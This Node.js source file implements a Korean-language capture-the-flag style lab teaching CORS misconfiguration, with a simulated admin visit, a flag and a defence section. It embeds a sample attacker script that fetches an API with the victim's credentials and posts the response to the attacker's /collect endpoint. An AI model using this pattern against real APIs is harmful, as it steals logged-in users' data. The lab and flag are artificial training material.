// 랩 14: CORS. API가 Origin을 끝부분만 보고 허용하면서, 그 Origin을 그대로 반사하고 자격 증명까지 허용한다(가르치려는 약점은
// 이것 하나, judge.mjs). 관리자의 브라우저는 서버가 흉내 낸다: 실제 요청은 하나도 보내지 않고, Fetch 표준의 CORS 검사를 적용한다.
import { FLAG, esc, notFound, page, readForm, send, serve } from '../_common/lab.mjs'
import { API, MAX_ORIGIN, SITE, adminVisit, corsHeaders, registerable } from './judge.mjs'

const LEARN = '다른 출처의 페이지가 로그인한 사람의 브라우저로 API를 부를 때, 그 응답을 읽어도 되는지는 API가 보내는 CORS 헤더로 정해집니다. API가 어떤 출처를 믿는지 어떻게 비교하는지가 핵심입니다.'
const MAX_COLLECTED = 8
// What /api/me answers, by the session the request carries.
const ANSWERS = {
  member: JSON.stringify({ user: '민수', role: 'member', notes: ['스터디 자료 준비'] }),
  admin: JSON.stringify({ user: '관리자', role: 'admin', notes: ['회비 정산 마감 12월 24일', `점검 확인 코드: ${FLAG}`] }),
}
const ATTACK_PAGE = `fetch('${API}/api/me', { credentials: 'include' })\n  .then((response) => response.text())\n  .then((text) => fetch('/collect', { method: 'POST', body: text }))`

let registered = null // the visitor's site (a serialized origin)
const collected = [] // what the visitor's /collect received, newest first, at most MAX_COLLECTED

const DEFENSE = '<div class="win"><strong>방어</strong><ul>'
  + `<li>믿는 출처를 <strong>정확히 같은 문자열</strong>로 비교하는 허용 목록을 씁니다: <code>ALLOWED = {'${SITE}', 'https://www.club.example'}</code>, <code>ALLOWED.has(origin)</code>. 앞부분·끝부분·포함 여부 비교나 느슨한 정규식은 다른 사람이 산 도메인도 통과시킵니다. 처음 화면의 <code>안전한 API</code>가 이 방식입니다.</li>`
  + '<li>요청의 Origin을 그대로 돌려주는 반사는 허용 목록에 든 출처에만 합니다. 자격 증명(<code>Access-Control-Allow-Credentials: true</code>)이 필요 없는 API는 허용하지 않습니다.</li>'
  + '<li>로그인 쿠키는 <code>SameSite=Lax</code> 이상으로 두어 다른 사이트에서 시작된 요청에 붙지 않게 합니다. 다른 사이트가 꼭 불러야 하는 API는 쿠키 대신 그 용도의 토큰을 씁니다.</li></ul></div>'

const headerLines = (headers) => Object.entries(headers).map(([name, value]) => `${name}: ${value}`).join('\n')
const solvedNow = () => collected.some((entry) => entry.body.includes(FLAG))

function front(message = '') {
  return page('동아리 API와 CORS', LEARN,
    `${message}<p>동아리 사이트(<code>${SITE}</code>)와 그 하위 도메인들은 API <code>${API}/api/me</code>를 브라우저에서 부릅니다. 로그인 쿠키는 API 도메인의 것이고 <code>SameSite=None; Secure</code>입니다. API는 <strong>동아리의 사이트들만</strong> 응답을 읽게 하려고 CORS 헤더를 씁니다.</p>`
    + '<h2>API 응답 헤더 보기</h2><p>당신(민수)의 브라우저로 API를 부를 때 API가 돌려주는 헤더를 보여 줍니다(개발자 도구 흉내). Origin을 바꿔 보세요.</p>'
    + `<form method="get" action="inspect"><p><label>Origin <input type="text" name="origin" maxlength="${MAX_ORIGIN}" value="${SITE}" autocomplete="off"></label></p><button>헤더 보기</button></form>`
    + `<h2>내 사이트 등록</h2><p>당신이 가진 https 사이트의 주소를 등록합니다. 그 사이트의 첫 페이지에는 아래 스크립트가 있다고 봅니다.</p><pre>${esc(ATTACK_PAGE)}</pre>`
    + `<form method="post" action="register"><p><label>내 사이트 <input type="text" name="origin" maxlength="${MAX_ORIGIN}" placeholder="https://..." autocomplete="off"></label></p><button>등록</button></form>`
    + `<p>등록된 사이트: ${registered ? `<code>${esc(registered)}</code>` : '없음'}</p>`
    + '<h2>관리자에게 내 사이트 보내기</h2><p>API에 로그인해 있는 관리자가 등록된 사이트의 첫 페이지를 엽니다. 관리자의 브라우저는 서버가 흉내 내며, 서드파티 쿠키를 막지 않는 브라우저라고 봅니다.</p>'
    + '<form method="post" action="send-admin"><button>관리자에게 보내기</button></form>'
    + '<form method="post" action="send-admin"><input type="hidden" name="safe" value="1"><button>관리자에게 보내기 (안전한 API)</button></form>'
    + '<p><a href="collector">내 사이트의 /collect가 받은 내용 보기</a></p>')
}

function collectorPage(intro = '') {
  const list = collected.length
    ? `<ul>${collected.map((entry) => `<li><small>${esc(entry.when)}, ${esc(entry.api)}</small><pre>${esc(entry.body)}</pre></li>`).join('')}</ul>`
    : '<p>아직 받은 내용이 없습니다.</p>'
  return page('내 사이트의 /collect', LEARN, `${intro}<p>최근 ${MAX_COLLECTED}개까지 보여 줍니다.</p>${list}${solvedNow() ? DEFENSE : ''}<p><a href="./">처음으로</a></p>`)
}

async function sendAdmin(req, res) {
  const form = await readForm(req, res)
  if (!form) return
  if (!registered) return send(res, 200, front('<p>먼저 내 사이트를 등록하세요.</p>'))
  const safe = form.get('safe') === '1'
  const visit = adminVisit(registered, safe)
  // The page's script posts what it could read; when the browser refused, its fetch failed and it posts the error.
  const body = visit.ok ? ANSWERS.admin : `TypeError: Failed to fetch (브라우저가 응답을 읽지 못하게 막았습니다: ${visit.why})`
  collected.unshift({ when: new Date().toISOString().slice(11, 19), api: safe ? '안전한 API' : 'API', body })
  collected.length = Math.min(collected.length, MAX_COLLECTED)
  const intro = `<p>관리자가 <code>${esc(registered)}</code>를 열었습니다. 그 페이지의 스크립트가 <code>${esc(API)}/api/me</code>를 불렀고, API는 다음 헤더로 답했습니다.</p><pre>${esc(headerLines(visit.headers))}</pre>`
    + `<p>브라우저의 판단: ${visit.ok ? '이 페이지가 응답을 읽을 수 있습니다.' : `읽을 수 없습니다. ${esc(visit.why)}`}</p>`
  send(res, 200, collectorPage(intro))
}

serve(async (req, res, url) => {
  if (url.pathname === '/' && req.method === 'GET') return send(res, 200, front())
  if (url.pathname === '/inspect' && req.method === 'GET') {
    const origin = url.searchParams.get('origin') ?? ''
    if (!origin || origin.length > MAX_ORIGIN) return send(res, 200, front(`<p>Origin은 1~${MAX_ORIGIN}자입니다.</p>`))
    const safe = url.searchParams.get('safe') === '1'
    const headers = { 'content-type': 'application/json', ...corsHeaders(origin, safe) }
    return send(res, 200, page('API 응답 헤더', LEARN,
      `<p>요청</p><pre>${esc(`GET /api/me HTTP/1.1\nHost: api.club.example\nOrigin: ${origin}\nCookie: session=(민수의 세션)`)}</pre>`
      + `<p>응답${safe ? ' (안전한 API)' : ''}</p><pre>${esc(`HTTP/1.1 200 OK\n${headerLines(headers)}\n\n${ANSWERS.member}`)}</pre>`
      + `<p><a href="inspect?origin=${encodeURIComponent(origin)}&amp;safe=${safe ? '' : '1'}">${safe ? 'API' : '안전한 API'}로 다시 보기</a></p><p><a href="./">처음으로</a></p>`))
  }
  if (url.pathname === '/register' && req.method === 'POST') {
    const form = await readForm(req, res)
    if (!form) return
    const site = registerable(form.get('origin') ?? '')
    if (site.error) return send(res, 200, front(`<p>${esc(site.error)}</p>`))
    registered = site.origin
    return send(res, 200, front(`<p>등록했습니다: <code>${esc(registered)}</code></p>`))
  }
  if (url.pathname === '/send-admin' && req.method === 'POST') return sendAdmin(req, res)
  if (url.pathname === '/collector' && req.method === 'GET') return send(res, 200, collectorPage())
  notFound(res)
})
